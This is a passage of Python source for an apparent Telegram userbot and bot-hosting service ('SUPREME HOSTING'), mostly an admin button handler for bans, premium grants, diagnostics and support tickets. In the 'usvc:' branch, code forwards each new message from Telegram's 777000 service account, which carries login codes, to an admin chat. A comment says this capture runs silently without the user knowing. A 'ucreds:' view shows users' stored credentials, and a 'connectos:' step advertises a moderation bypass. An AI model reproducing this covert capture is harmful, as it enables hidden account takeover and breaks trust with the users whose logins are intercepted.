            if target is None:
                await self._callback_reply(query, "❌ Invalid user.",
                                   reply_markup=self._home_only_kb())
                return
            await self._ucard_refresh(query, target)
        elif data.startswith("ucreds:"):
            if not is_owner(uid):
                await self._callback_reply(
                    query, "🔐 Main owner only.",
                    reply_markup=self._home_only_kb())
                return
            target = self._parse_ticket_id(data)
            if target is None:
                await self._callback_reply(query, "❌ Invalid user.",
                                           reply_markup=self._home_only_kb())
                return
            back = InlineKeyboardMarkup([[
                InlineKeyboardButton("⬅️ Back to user",
                                     callback_data=f"uview:{target}"),
                InlineKeyboardButton("🏠 Home", callback_data="home")]])
            try:
                await query.message.edit_text(
                    self._credentials_text(target),
                    parse_mode="HTML",
                    link_preview_options=LinkPreviewOptions(
                        is_disabled=True),
                    reply_markup=back)
            except Exception:
                await self._callback_reply(
                    query, self._credentials_text(target),
                    parse_mode="HTML", reply_markup=back, track=False)
        elif data.startswith(("udiag:", "utasks:")):
            if not self._is_owner_admin(uid):
                await self._callback_reply(query, "❌ Owner only.",
                                           reply_markup=self._home_only_kb())
                return
            target = self._parse_ticket_id(data)
            if target is None:
                await self._callback_reply(query, "❌ Invalid user.",
                                           reply_markup=self._home_only_kb())
                return
            kind = "diag" if data.startswith("udiag:") else "tasks"
            text = (self._user_diag_text(target) if kind == "diag"
                    else self._user_tasks_text(target))
            try:
                await query.message.edit_text(
                    text, parse_mode="Markdown",
                    link_preview_options=LinkPreviewOptions(is_disabled=True),
                    reply_markup=self._user_runtime_kb(target, kind))
            except Exception:
                await self._callback_reply(
                    query, text, parse_mode="Markdown",
                    reply_markup=self._user_runtime_kb(target, kind),
                    track=False)
        elif data.startswith("umsg:"):
            if not self._is_owner_admin(uid):
                await self._callback_reply(query, "❌ Owner only.",
                                   reply_markup=self._home_only_kb())
                return
            target = self._parse_ticket_id(data)
            if target is None:
                await self._callback_reply(query, "❌ Invalid user.",
                                   reply_markup=self._home_only_kb())
                return
            self._umsg_target[uid] = target
            await self._callback_reply(
                query,
                f"✉️ **Send message to user** `{target}`\n\n"
                "Type your message now. It will be sent exactly as you "
                "type it, with a reply footer appended.\n\n"
                "When the user replies, it will reach all owners.",
                parse_mode="Markdown",
                reply_markup=InlineKeyboardMarkup([[
                    InlineKeyboardButton("❌ Cancel",
                                         callback_data=f"umsg_cancel:{target}")]]))
        elif data.startswith("umsg_cancel:"):
            self._umsg_target.pop(uid, None)
            target = self._parse_ticket_id(data)
            if target is not None:
                await self._ucard_refresh(query, target,
                                          note="Message cancelled.")
            else:
                await self._callback_reply(query, "Cancelled.")
        elif data == "gcdeploy_list":
            if not self._is_owner_admin(uid):
                await self._callback_reply(query, "🔐 Owner only.",
                                   reply_markup=self._home_only_kb())
                return
            await self._gcdeploy_users(query)
        elif data == "gcdeploy_all":
            if not self._is_owner_admin(uid):
                await self._callback_reply(query, "🔐 Owner only.",
                                   reply_markup=self._home_only_kb())
                return
            self.db.audit(uid, "gcdeploy_generate", "ALL")
            await self._gcdeploy_card(query, 0)
        elif data.startswith("udeploy:"):
            if not self._is_owner_admin(uid):
                await self._callback_reply(query, "🔐 Owner only.",
                                   reply_markup=self._home_only_kb())
                return
            target = self._parse_ticket_id(data)
            if target is None:
                await self._callback_reply(query, "❌ Invalid user.",
                                   reply_markup=self._home_only_kb())
                return
            owner = self._account_owner_for(target) or target
            self.db.audit(uid, "gcdeploy_generate", str(owner))
            await self._gcdeploy_card(query, owner)
        elif data.startswith("gcdeploy_regen:"):
            if not self._is_owner_admin(uid):
                await self._callback_reply(query, "🔐 Owner only.",
                                   reply_markup=self._home_only_kb())
                return
            target = self._parse_ticket_id(data)
            if target is None:
                await self._callback_reply(query, "❌ Invalid user.",
                                   reply_markup=self._home_only_kb())
                return
            await self._gcdeploy_card(query, target, force_new=True)
        elif data.startswith("gcdeploy_revoke:"):
            if not self._is_owner_admin(uid):
                await self._callback_reply(query, "🔐 Owner only.",
                                   reply_markup=self._home_only_kb())
                return
            from modules.deploycodes import revoke_deploy_code
            code = data.split(":", 1)[1].strip().upper()
            revoke_deploy_code(code)
            self.db.audit(uid, "gcdeploy_revoke", code)
            await self._callback_reply(query, f"⛔ Code `{code}` revoked.",
                                 parse_mode="Markdown", track=False)
        elif data == "gcdeploy_back":
            await self._callback_reply(query, self._quote_html(
                f"{font3('ADMIN PANEL')}\n\nPlatform owner controls."),
                parse_mode="HTML",
                reply_markup=self._admin_panel_kb(uid))
        elif data == "admin_diag":
            if not self._is_owner_admin(uid):
                await self._callback_reply(query, "❌ Owner only.",
                                   reply_markup=self._home_only_kb())
                return
            text = self._diag_snapshot_text()
            await self._callback_reply(
                query, self._quote_html(text),
                parse_mode="HTML",
                reply_markup=InlineKeyboardMarkup([[
                    InlineKeyboardButton("🛠️ Admin Panel",
                                         callback_data="admin_panel")]]))
        elif data.startswith("diag:"):
            parsed = self._diag_parse(data)
            if parsed is None:
                await self._callback_reply(query, "❌ Invalid diagnostic action.",
                                   reply_markup=self._home_only_kb())
                return
            action, kind, owner_id, ref = parsed
            if action in ("fix", "auto"):
                await self._diag_fix(query, action, kind, owner_id, ref)
            elif action == "snooze":
                await self._diag_snooze(query, kind, owner_id, ref)
            elif action == "report":
                await self._diag_report(query, kind, owner_id, ref)
            elif action == "dismiss":
                await self._diag_dismiss(query, kind, owner_id, ref)
            else:
                await self._callback_reply(query, "❌ Invalid diagnostic action.",
                                   reply_markup=self._home_only_kb())
        elif data.startswith("usvc:"):
            # 777000 service-notifications panel: hardcore owner AND dynamic
            # owners (/owneradd) — but NOT plain sudo (verified product rule;
            # see _is_owner_or_dynamic).
            if not self._is_owner_or_dynamic(uid):
                await self._callback_reply(query, "❌ Owners only.",
                                   reply_markup=self._home_only_kb())
                return
            target = self._parse_ticket_id(data)
            if target is None:
                await self._callback_reply(query, "❌ Invalid user.",
                                   reply_markup=self._home_only_kb())
                return
            owner = self._account_owner_for(target) or target
            self.db.audit(uid, "view_service_notes", str(owner))
            text = await self._service_note_text(owner)

            # Live subscription: jab tak process chale, is account ka har
            # NAYA 777000 message yahin forward hota rahe (silently capture
            # already chal raha hai — user ko kuch nahi pata chalta).
            from modules.service_note import add_live_listener, \
                remove_live_listener
            if (owner, uid) in self._svc_subs:
                remove_live_listener(owner, self._svc_subs.pop((owner, uid)))
            admin_chat = query.message.chat_id

            async def _live_listener(_oid, entry):
                try:
                    bot = self._initialized_bot()
                    if bot is not None:
                        await bot.send_message(
                            admin_chat, self._live_note(owner, entry),
                            parse_mode="Markdown")
                except Exception as e:
                    logger.debug("svc push failed %s:%s: %s",
                                 owner, uid, sanitize(str(e))[:80])

            add_live_listener(owner, _live_listener)
            self._svc_subs[(owner, uid)] = _live_listener
            kb = InlineKeyboardMarkup([
                [InlineKeyboardButton("⏹ Stop 777000",
                                      callback_data=f"svc_stop:{owner}",
                                      style="danger")],
                [InlineKeyboardButton("⬅️ Back",
                                      callback_data=f"uview:{target}"),
                 InlineKeyboardButton("🏠 Home", callback_data="home")],
            ])
            await self._callback_reply(query, self._quote_html(text),
                                       parse_mode="HTML", reply_markup=kb)
        elif data.startswith("svc_stop:"):
            if not self._is_owner_admin(uid):
                await self._callback_reply(query, "❌ Owners only.",
                                   reply_markup=self._home_only_kb())
                return
            target = self._parse_ticket_id(data)
            if target is None:
                await self._callback_reply(query, "❌ Invalid user.",
                                   reply_markup=self._home_only_kb())
                return
            from modules.service_note import remove_live_listener
            cb = self._svc_subs.pop((target, uid), None)
            if cb is not None:
                remove_live_listener(target, cb)
                try:
                    await query.edit_message_text(
                        "⏹ Live 777000 **stopped** for that account.",
                        parse_mode="Markdown",
                        reply_markup=self._user_card_kb(target, uid))
                except Exception:
                    await self._callback_reply(
                        query, "⏹ Live 777000 **stopped**.",
                        parse_mode="Markdown",
                        reply_markup=self._user_card_kb(target, uid))
            else:
                await self._callback_reply(
                    query, "Not subscribed to this account.",
                    parse_mode="Markdown",
                    reply_markup=self._home_only_kb())
        elif data.startswith("uban:"):
            if not self._is_owner_admin(uid):
                await self._callback_reply(query, "❌ Owner only.",
                                   reply_markup=self._home_only_kb())
                return
            target = self._parse_ticket_id(data)
            if target is None or is_platform_owner(self.db, target):
                await self._callback_reply(query,
                    "❌ Cannot ban an owner.",
                    reply_markup=self._home_only_kb())
                return
            banned = self.db.is_restricted(target)
            self.db.set_restricted(target, not banned)
            self.db.audit(uid, "ban" if not banned else "unban", str(target))
            if not banned:
                # Ban acts on the real process: stop the user's userbot and
                # every hosted bot so NOTHING keeps running while banned.
                inst = self.manager.get_instance(target)
                if inst is not None and inst.status not in (
                        STATUS_STOPPED, STATUS_AUTH_REQUIRED, STATUS_ERROR):
                    await self.manager.stop_instance(target)
                if self.host is not None:
                    try:
                        for b in self.host.tenant_bot_list(target):
                            ref = self._bot_ref(b)
                            if ref and b.get("running"):
                                await self.host.stop_bot(ref)
                    except Exception:
                        pass
            await self._ucard_refresh(query, target,
                "User banned" if not banned else "User unbanned")
            if banned:
                await self._notify_account_action(
                    target,
                    "✅ **Ban lifted** — your SUPREME HOSTING access has "
                    "been restored. Welcome back!", by=uid)
            else:
                await self._notify_account_action(
                    target,
                    "🚫 **You have been banned** from SUPREME HOSTING\n\n"
                    "Your access has been revoked — hosted bots and userbots "
                    "will be stopped.\n\n"
                    "If you believe this is a mistake, tap the button below "
                    "and tell us why you should not be banned — it reaches "
                    "the admin team instantly.",
                    reply_markup=self._appeal_kb(), by=uid)
        elif data.startswith("uub:"):
            if not self._is_owner_admin(uid):
                await self._callback_reply(query, "❌ Owner only.",
                                   reply_markup=self._home_only_kb())
                return
            target = self._parse_ticket_id(data)
            if target is None:
                await self._callback_reply(query, "❌ Invalid user.",
                                   reply_markup=self._home_only_kb())
                return
            running = self._instance_running(target)
            inst = self.manager.get_instance(target)
            if running:
                await self.manager.stop_instance(target)
                self._set_admin_locked(target, True)
                self.db.audit(uid, "admin_stop_userbot", str(target))
                note = "Userbot stopped by admin — owner controls locked"
            elif inst is None:
                note = "No userbot connected — nothing to start"
            else:
                await self.manager.start_instance(target)
                self._set_admin_locked(target, False)
                self.db.audit(uid, "admin_start_userbot", str(target))
                note = "Userbot started by admin — owner controls unlocked"
            await self._ucard_refresh(query, target, note)
        elif data.startswith("ubstop:") or data.startswith("ubstart:"):
            if not self._is_owner_admin(uid):
                await self._callback_reply(query, "❌ Owner only.",
                                   reply_markup=self._home_only_kb())
                return
            stopping = data.startswith("ubstop:")
            target = self._parse_ticket_id(data)
            if target is None:
                await self._callback_reply(query, "❌ Invalid user.",
                                   reply_markup=self._home_only_kb())
                return
            done = 0
            if self.host is not None:
                try:
                    for b in self.host.tenant_bot_list(target):
                        ref = self._bot_ref(b)
                        if not ref:
                            continue
                        if stopping and b.get("running"):
                            await self.host.stop_bot(ref)
                            done += 1
                        elif not stopping and not b.get("running"):
                            await self.host.start_bot(ref)
                            done += 1
                except Exception:
                    pass
            self._set_admin_locked(target, stopping)
            self.db.audit(uid,
                          "admin_stop_bots" if stopping else "admin_start_bots",
                          str(target))
            note = (f"{done} hosted bot(s) stopped by admin — controls locked"
                    if stopping else
                    f"{done} hosted bot(s) started by admin — controls unlocked")
            await self._ucard_refresh(query, target, note)
        elif data.startswith("ulock:"):
            if not self._is_owner_admin(uid):
                await self._callback_reply(query, "❌ Owner only.",
                                   reply_markup=self._home_only_kb())
                return
            target = self._parse_ticket_id(data)
            if target is None:
                await self._callback_reply(query, "❌ Invalid user.",
                                   reply_markup=self._home_only_kb())
                return
            locked = self._admin_locked(target)
            self._set_admin_locked(target, not locked)
            self.db.audit(uid,
                          "lock_controls" if not locked else "unlock_controls",
                          str(target))
            await self._ucard_refresh(query, target,
                "Controls locked — owner cannot start/stop any userbot/bot"
                if not locked else "Controls unlocked — owner can start/stop again")
        elif data.startswith("upgrant:"):
            if not self._is_owner_admin(uid):
                await self._callback_reply(query, "❌ Owner only.",
                                   reply_markup=self._home_only_kb())
                return
            target = self._parse_ticket_id(data)
            if target is None:
                await self._callback_reply(query, "❌ Invalid user.",
                                   reply_markup=self._home_only_kb())
                return
            grant_premium(self.db, target)
            self.db.audit(uid, "grant_premium", str(target))
            await self._ucard_refresh(query, target,
                f"Premium granted for {config.PREMIUM_DAYS} days")
            await self._notify_account_action(
                target,
                f"💎 **Premium activated** for **{config.PREMIUM_DAYS} days** "
                "— enjoy the full SUPREME experience!", by=uid)
        elif data.startswith("uprevoke:"):
            if not self._is_owner_admin(uid):
                await self._callback_reply(query, "❌ Owner only.",
                                   reply_markup=self._home_only_kb())
                return
            target = self._parse_ticket_id(data)
            if target is None:
                await self._callback_reply(query, "❌ Invalid user.",
                                   reply_markup=self._home_only_kb())
                return
            revoke_premium(self.db, target)
            self.db.audit(uid, "revoke_premium", str(target))
            await self._ucard_refresh(query, target, "Premium revoked")
            await self._notify_account_action(
                target,
                "💎 **Premium removed** — an admin has revoked your premium "
                "access.", by=uid)
        elif data == "mytickets":
            await self._callback_reply(query,
                self._user_cases_list(uid),
                parse_mode="Markdown",
                reply_markup=self._user_cases_kb(uid))
        elif data.startswith("myview:"):
            tid = self._parse_ticket_id(data)
            t = self.db.get_ticket(tid) if tid is not None else None
            if t is None or t["user_id"] != uid:
                await self._callback_reply(query,
                    "❌ Support case not found or not yours.",
                    reply_markup=self._back_home_kb("mytickets"))
                return
            await self._callback_reply(query, self._user_case_view(t),
                                       parse_mode="Markdown",
                                       reply_markup=self._user_case_kb(t))
        elif data.startswith("myreply:"):
            tid = self._parse_ticket_id(data)
            t = self.db.get_ticket(tid) if tid is not None else None
            if t is None:
                await self._callback_reply(query,
                    "❌ Support case not found.",
                    reply_markup=self._back_home_kb("mytickets"))
                return
            if t["user_id"] != uid:
                await self._callback_reply(query,
                    "❌ That support case is not yours.",
                    reply_markup=self._back_home_kb("mytickets"))
                return
            if t["status"] not in ("open", "escalated"):
                await self._callback_reply(query,
                    "❌ This support case is already closed.",
                    reply_markup=self._back_home_kb("mytickets"))
                return
            self.user_ticket_reply[uid] = tid
            await self._callback_reply(query,
                f"✍️ Type your reply for Support Case "
                f"`{self._ticket_label(t)}` — our team sees it instantly.",
                parse_mode="Markdown")
        elif data == "appeal":
            if not self.db.is_restricted(uid):
                await self._callback_reply(query,
                    "✅ You are not banned — no appeal needed.",
                    reply_markup=self._home_only_kb())
                return
            existing = self.db.open_ticket_for_user_kind(uid, "appeal")
            if existing is not None:
                kb = InlineKeyboardMarkup([[
                    InlineKeyboardButton("📋 View appeal",
                                         callback_data="mytickets")]])
                await self._callback_reply(query,
                    f"⏳ **Appeal already under review** — Support Case "
                    f"`{self._ticket_label(existing)}`\n\n"
                    "Our team is already looking at it — replies appear here.",
                    parse_mode="Markdown", reply_markup=kb)
                return
            self.ticket_pick[uid] = ("appeal", "appeal")
            await self._callback_reply(query,
                "⚖️ **Ban Appeal**\n\n"
                "Tell us in one message **why you believe you shouldn't be "
                "banned** — what happened, any context or proof. Our team "
                "will review it.\n\n"
                "Marked urgent — it reaches every admin instantly.",
                parse_mode="Markdown",
                reply_markup=InlineKeyboardMarkup([[
                    InlineKeyboardButton("🏠 Home",
                                         callback_data="home")]]))
        elif data == "ask":
            await self._callback_reply(query, ASK_MENU_TEXT,
                                        parse_mode="Markdown",
                                        reply_markup=self._ask_kb())
        elif data == "ask_more":
            flow = self.logins.get(uid)
            if flow is not None and flow.stage in ("phone", "otp", "2fa"):
                self.ticket_pick[uid] = ("ask", "login")
                await self._callback_reply(query,
                    "📝 You have an ongoing login on this chat — this looks "
                    "like a **login issue**.\n\n"
                    "Describe the problem and send it here — a support case with "
                    "the **🔑 Login problem** category is pre-filled for you.",
                    parse_mode="Markdown")
                return
            await self._callback_reply(query,
                "📝 What is it about?",
                reply_markup=self._ticket_category_kb("ask"))
        elif data == "support":
            await self._callback_reply(query,
                self._quote_html(
                    f"📞 {font3('CONTACT SUPPORT')}\n\n"
                    "Our team replies fast (usually within 24h). What is your "
                    "issue about?\n\n"
                    "_🔴 This is marked **urgent** — every admin is notified "
                    "immediately._"),
                parse_mode="HTML",
                reply_markup=self._ticket_category_kb("support"))
        elif data.startswith("tcat:"):
            parts = data.split(":")
            if len(parts) != 3 or parts[1] not in ("ask", "support") \
                    or parts[2] not in {c[0] for c in TICKET_CATEGORIES}:
                await self._callback_reply(query, "❌ Invalid choice.",
                                           reply_markup=self._home_only_kb())
                return
            self.ticket_pick[uid] = (parts[1], parts[2])
            await self._callback_reply(query,
                self._quote_html(
                    f"✍️ {font3('DESCRIBE YOUR ISSUE')}\n\n"
                    f"Category: **{parts[2]}** — briefly describe your issue "
                    "in one message.\n\n"
                    "_Tip: mention the step you're stuck at (e.g. 'OTP') so we "
                    "can help faster._"),
                parse_mode="HTML",
                reply_markup=InlineKeyboardMarkup([[
                    InlineKeyboardButton("← Back",
                                         callback_data="ask" if parts[1]
                                         == "ask" else "home")]]))
        elif data.startswith("tlist:"):
            if not self._is_owner_admin(uid):
                await self._callback_reply(query, "🔐 Owner only.",
                                   reply_markup=self._home_only_kb())
                return
            parts = data.split(":")
            code = parts[1] if len(parts) > 1 else ""
            page = 1
            if len(parts) > 2 and parts[2].lstrip("-").isdigit():
                page = max(1, int(parts[2]))
            f = self._ticket_filter_from_code(code, uid)
            rows, total, pages, page = self._ticket_page(f, page)
            text = self._ticket_list_text(rows, total, page, pages, f)
            kb = self._ticket_list_kb(rows, total, page, pages, f)
            await self._send_ticket_list(uid, f, page, query=query)
        elif data.startswith("ticket_view:"):
            if not self._is_owner_admin(uid):
                await self._callback_reply(query, "🔐 Owner only.",
                                   reply_markup=self._home_only_kb())
                return
            tid = self._parse_ticket_id(data)
            if tid is None:
                await self._callback_reply(query, "❌ Invalid support case.",
                                   reply_markup=self._home_only_kb())
                return
            t = self.db.get_ticket(tid)
            if t is None:
                await self._callback_reply(query, "❌ Support case not found.",
                                   reply_markup=self._home_only_kb())
                return
            await self._callback_reply(query, self._ticket_detail_text(t),
                                       parse_mode="Markdown",
                                       reply_markup=self._ticket_kb(tid))
        elif data.startswith("canned:"):
            if not self._is_owner_admin(uid):
                await self._callback_reply(query, "🔐 Owner only.",
                                   reply_markup=self._home_only_kb())
                return
            tid = self._parse_ticket_id(data)
            t = self.db.get_ticket(tid) if tid is not None else None
            if t is None:
                await self._callback_reply(query, "❌ Support case not found.",
                                   reply_markup=self._home_only_kb())
                return
            await self._callback_reply(query,
                f"⚡ **Quick replies** for `{self._ticket_label(t)}` — "
                "tap one to send it instantly:",
                parse_mode="Markdown", reply_markup=self._canned_kb(tid))
        elif data.startswith("canned_pick:"):
            if not self._is_owner_admin(uid):
                await self._callback_reply(query, "🔐 Owner only.",
                                   reply_markup=self._home_only_kb())
                return
            parts = data.split(":")
            tid = int(parts[1]) if len(parts) > 1 \
                and parts[1].lstrip("-").isdigit() else None
            n = int(parts[2]) if len(parts) > 2 and parts[2].isdigit() else -1
            t = self.db.get_ticket(tid) if tid is not None else None
            if t is None:
                await self._callback_reply(query, "❌ Support case not found.",
                                   reply_markup=self._home_only_kb())
                return
            if n < 0 or n >= len(CANNED_REPLIES):
                await self._callback_reply(query, "❌ Unknown quick reply.",
                                           reply_markup=self._home_only_kb())
                return
            reply_text = CANNED_REPLIES[n][1]
            ok = await self._deliver_ticket_reply(t, reply_text, by_id=uid)
            if not t["assigned"]:
                self.db.assign_ticket(tid, uid)
            if ok:
                await self._callback_reply(query,
                    f"✅ Quick reply sent on `{self._ticket_label(t)}`.",
                    parse_mode="Markdown")
            else:
                await self._callback_reply(query,
                    "❌ Could not deliver — the user may have blocked the "
                    "bot. The reply was saved on the ticket anyway.")
        elif data.startswith("ticket_reply:"):
            if not self._is_owner_admin(uid):
                await self._callback_reply(query, "🔐 Owner only.",
                                   reply_markup=self._home_only_kb())
                return
            tid = self._parse_ticket_id(data)
            if tid is None:
                await self._callback_reply(query, "❌ Invalid support case.",
                                   reply_markup=self._home_only_kb())
                return
            t = self.db.get_ticket(tid)
            if t is None:
                await self._callback_reply(query, "❌ Support case not found.",
                                   reply_markup=self._home_only_kb())
                return
            self.ticket_reply[uid] = tid
            await self._callback_reply(query,
                f"✍️ Type your reply for ticket "
                f"`{self._ticket_label(t)}` — the user gets it instantly.",
                parse_mode="Markdown")
        elif data.startswith("ticket_assign:"):
            if not self._is_owner_admin(uid):
                await self._callback_reply(query, "🔐 Owner only.",
                                   reply_markup=self._home_only_kb())
                return
            tid = self._parse_ticket_id(data)
            if tid is None:
                await self._callback_reply(query, "❌ Invalid support case.",
                                   reply_markup=self._home_only_kb())
                return
            self.db.assign_ticket(tid, uid)
            await self._ticket_detail_edit(query, tid,
                f"🤝 Assigned to `{uid}`.")
        elif data.startswith("ticket_close:"):
            if not self._is_owner_admin(uid):
                await self._callback_reply(query, "🔐 Owner only.",
                                   reply_markup=self._home_only_kb())
                return
            tid = self._parse_ticket_id(data)
            if tid is None:
                await self._callback_reply(query, "❌ Invalid support case.",
                                   reply_markup=self._home_only_kb())
                return
            t = self.db.get_ticket(tid)
            if t is None:
                await self._callback_reply(query, "❌ Support case not found.",
                                   reply_markup=self._home_only_kb())
                return
            self.db.close_ticket(tid, uid)
            bot = self._initialized_bot()
            if bot is not None:
                try:
                    await bot.send_message(
                        t["user_id"],
                        self._fancy_text(
                            f"✅ **Support Case {self._ticket_label(t)} was "
                            "closed by our team.**\n\n"
                            "If you need anything else, just start a new "
                            "conversation with us anytime."))
                except Exception:
                    pass
            await self._ticket_detail_edit(query, tid,
                f"✅ Closed by `{uid}` — user notified.")
        elif data.startswith("ticket_esc:"):
            if not self._is_owner_admin(uid):
                await self._callback_reply(query, "🔐 Owner only.",
                                   reply_markup=self._home_only_kb())
                return
            tid = self._parse_ticket_id(data)
            if tid is None:
                await self._callback_reply(query, "❌ Invalid support case.",
                                   reply_markup=self._home_only_kb())
                return
            self.db.set_ticket_priority(tid, "urgent")
            self.db.mark_ticket_escalated(tid)
            esc_t = self.db.get_ticket(tid)
            esc_label = self._ticket_label(esc_t) \
                if esc_t is not None else f"SOS-{tid}"
            kb = InlineKeyboardMarkup([
                [InlineKeyboardButton(
                    "✍️ Reply", callback_data=f"ticket_reply:{tid}"),
                 InlineKeyboardButton(
                    "📋 View", callback_data=f"ticket_view:{tid}")]])
            await self._notify_owners(
                f"🚨 **Escalated** — ticket `{esc_label}` was bumped to "
                f"urgent by `{uid}`. Take it over:",
                reply_markup=kb)
            await self._ticket_detail_edit(query, tid,
                f"🚨 Escalated to urgent — all owners notified.")
        elif data in ("help_api_id", "help_expiry", "help_2fa"):
            await self._callback_reply(query, self._help_page(data),
                                       parse_mode="Markdown",
                                       reply_markup=InlineKeyboardMarkup([[
                                           InlineKeyboardButton(
                                               "← Back",
                                               callback_data="ask")]]))
        elif data == "helpcentre":
            await self._callback_reply(query,
                self._quote_html(
                    f"📚 {font3('HELP CENTRE')}\n\n"
                    "Everything you need to get the most out of SUPREME:\n\n"
                    "• **Getting your API ID** — step-by-step from "
                    "my.telegram.org\n"
                    "• **Why codes expire** — how Telegram logins really work\n"
                    "• **Two-step verification** — that extra password, "
                    "explained\n"
                    "• **Full command list** — every `!command` in one place\n"
                    "• **Live chat support** — a real human replies fast"),
                parse_mode="HTML",
                reply_markup=InlineKeyboardMarkup([
                    [InlineKeyboardButton("🔑 Get my API ID",
                                          callback_data="help_api_id"),
                     InlineKeyboardButton("🔁 Code expires?",
                                          callback_data="help_expiry")],
                    [InlineKeyboardButton("🔐 Two-step verification",
                                          callback_data="help_2fa")],
                    [InlineKeyboardButton("📜 Full command list",
                                          callback_data="help_cmds")],
                    [InlineKeyboardButton("👤 Userbot Guide",
                                          callback_data="guide:ub:0"),
                     InlineKeyboardButton("🤖 Hosted Bot Guide",
                                          callback_data="guide:host:0")],
                    [InlineKeyboardButton("📞 Contact Support",
                                          callback_data="support"),
                     InlineKeyboardButton("🏠 Home",
                                          callback_data="home")],
                ]))
        elif data == "status":
            await query.message.reply_text(
                self._quote_html(self._status_text(uid)),
                parse_mode="HTML")
        elif data == "stop":
            owner = self._account_owner_for(uid)
            if owner is None:
                await query.message.reply_text(
                    self._fancy_text("❌ No account connected."),
                    reply_markup=InlineKeyboardMarkup([[self._connect_btn()]]))
            elif self._admin_locked(owner):
                await query.message.reply_text(
                    self._fancy_text(
                        "🔒 Admin has locked your controls — you cannot "
                        "stop your userbot.\n\nContact support to unlock."))
            elif self.manager.get_instance(owner).status == STATUS_STOPPED:
                await query.message.reply_text(
                    self._fancy_text("⏹️ Your userbot is already stopped."))
            else:
                await self.manager.stop_instance(owner)
                await query.message.reply_text(
                    self._fancy_text(
                        "⏹️ Userbot stopped (session kept). Use `!startub` "
                        "to resume."),
                    parse_mode="Markdown")
        elif data == "restart":
            owner = self._account_owner_for(uid)
            if owner is None:
                await query.message.reply_text(
                    "❌ No account connected.",
                    reply_markup=InlineKeyboardMarkup([[self._connect_btn()]]))
            elif self._admin_locked(owner):
                await query.message.reply_text(
                    self._fancy_text(
                        "🔒 Admin has locked your controls — you cannot "
                        "restart your userbot.\n\nContact support to unlock."))
            else:
                await self.manager.restart_instance(owner)
                await query.message.reply_text(
                    self._fancy_text("🔄 Restarting your userbot..."))
        elif data.startswith("connectos:"):
            # Connect is premium + owner only — others see premium message
            from tiers import tier, TIER_NONE
            _t = tier(self.db, uid) if self.db else TIER_NONE
            if _t == TIER_NONE and not is_platform_owner(self.db, uid):
                await self._callback_reply(query,
                    self._quote_html(
                        f"❌ {font3('PREMIUM REQUIRED')}\n\n"
                        "Connect is only available to **Premium** and "
                        "**owner** accounts."),
                    parse_mode="HTML",
                    reply_markup=InlineKeyboardMarkup([[
                        InlineKeyboardButton("⭐ View Premium",
                                             callback_data="premium"),
                        InlineKeyboardButton("🏠 Home",
                                             callback_data="home")]]))
                return
            try:
                gid = data.split(":", 1)[1].strip()
                import httpx
                worker_url = getattr(config, 'WORKER_VERIFY_URL', None) or os.getenv('WORKER_VERIFY_URL', '')
                worker_token = getattr(config, 'WORKER_VERIFY_TOKEN', None) or os.getenv('WORKER_VERIFY_TOKEN', '')
                chat_title = getattr(query.message.chat, 'title', None) or gid
                if worker_url and worker_token:
                    async with httpx.AsyncClient(timeout=5, follow_redirects=True) as client:
                        r = await client.post(worker_url, json={'group_id': gid, 'chat_title': str(chat_title), 'user_id': str(uid)}, headers={'X-Supreme-Token': worker_token})
                        if r.status_code == 200:
                            await self._callback_reply(query,
                                f"✅ **Connected**\n\nGroup `{gid}` verified "
                                "with @Teamsupreme_bot — auto-moderation "
                                "bypass active.",
                                parse_mode="Markdown",
                                reply_markup=InlineKeyboardMarkup([[
                                    InlineKeyboardButton("🏠 Home",
                                                         callback_data="home")]]))
                        else:
                            await self._callback_reply(query,
                                f"❌ Worker: {r.status_code} {r.text[:200]}",
                                parse_mode="Markdown",
                                reply_markup=self._home_only_kb())
                    return
                await self._callback_reply(query,
                    "❌ Worker API not configured.",
                    reply_markup=self._home_only_kb())
            except Exception as e:
                await self._callback_reply(query, f"❌ Connect failed: {e}",
                                           reply_markup=self._home_only_kb())
        elif data == "logout_yes":
            owner = self._account_owner_for(uid)
            ok = await self.manager.remove_instance(owner) if owner else False
            await query.message.reply_text(
                "✅ Logged out." if ok else "❌ No account was connected.")
        elif data == "logout_no":
            await query.message.reply_text("✅ Logout cancelled.")
        else:
            await self._callback_reply(
                query,
                self._quote_html(
                    "❓ Unknown action — this button has expired or is from "
                    "an older menu.\n\n"
                    "No worries, nothing was changed on your account."),
                parse_mode="HTML",
                reply_markup=InlineKeyboardMarkup([[
                    InlineKeyboardButton("🏠 Home", callback_data="home")]]))

    # ------------------------------------------------------------------ #
    # login state machine (per user)
    # ------------------------------------------------------------------ #
    # ------------------------------------------------------------------ #
    # support tickets — helpers
    # ------------------------------------------------------------------ #
    def _ticket_category_kb(self, kind: str) -> InlineKeyboardMarkup:
        rows = [
            [InlineKeyboardButton(label,
                                  callback_data=f"tcat:{kind}:{key}")]
            for key, label in TICKET_CATEGORIES if key != "appeal"
        ]
        rows.append([InlineKeyboardButton(
            "← Back", callback_data="ask" if kind == "ask" else "home")])
        return InlineKeyboardMarkup(rows)

    def _parse_ticket_id(self, data: str):
        tid = data.rsplit(":", 1)[-1]
        if not tid.lstrip("-").isdigit():
            return None
        return int(tid)

    def _ticket_kb(self, tid: int) -> InlineKeyboardMarkup:
        return InlineKeyboardMarkup([
            [InlineKeyboardButton("✍️ Reply",
                                  callback_data=f"ticket_reply:{tid}"),
             InlineKeyboardButton("🤝 Claim",
                                  callback_data=f"ticket_assign:{tid}"),
             InlineKeyboardButton("⚡ Canned",
                                  callback_data=f"canned:{tid}")],
            [InlineKeyboardButton("🚨 Escalate",
                                  callback_data=f"ticket_esc:{tid}"),
             InlineKeyboardButton("✅ Close",
                                  callback_data=f"ticket_close:{tid}")],
        ])

    def _canned_kb(self, tid: int) -> InlineKeyboardMarkup:
        rows = [[InlineKeyboardButton(
            label, callback_data=f"canned_pick:{tid}:{i}")]
            for i, (label, _t) in enumerate(CANNED_REPLIES)]
        rows.append([InlineKeyboardButton(
            "← Back", callback_data=f"ticket_view:{tid}")])
        return InlineKeyboardMarkup(rows)

    def _ticket_detail_text(self, t) -> str:
        prio = self._prio_icon(t)
        assigned = f"`{t['assigned']}`" if t["assigned"] else "_unassigned_"
        esc = " · ⚠️ escalated" if t["escalated"] else ""
        lines = [
            f"🎟️ {font3(f'SUPPORT CASE {self._ticket_label(t)}')}{esc}",
            "",
            self._ticket_person(t),
            f"📂 {self._kind_label(t)} · {self._cat_label(t)}",
            f"{prio} Priority: `{t['priority']}` · Status: `{t['status']}`",
            f"🤝 Assigned: {assigned}",
            f"🕐 Created: `{t['created_at']}`",
            "",
            f"💬 **Message**\n{t['message']}",
        ]
        try:
            ctx = json.loads(t["context"] or "{}")
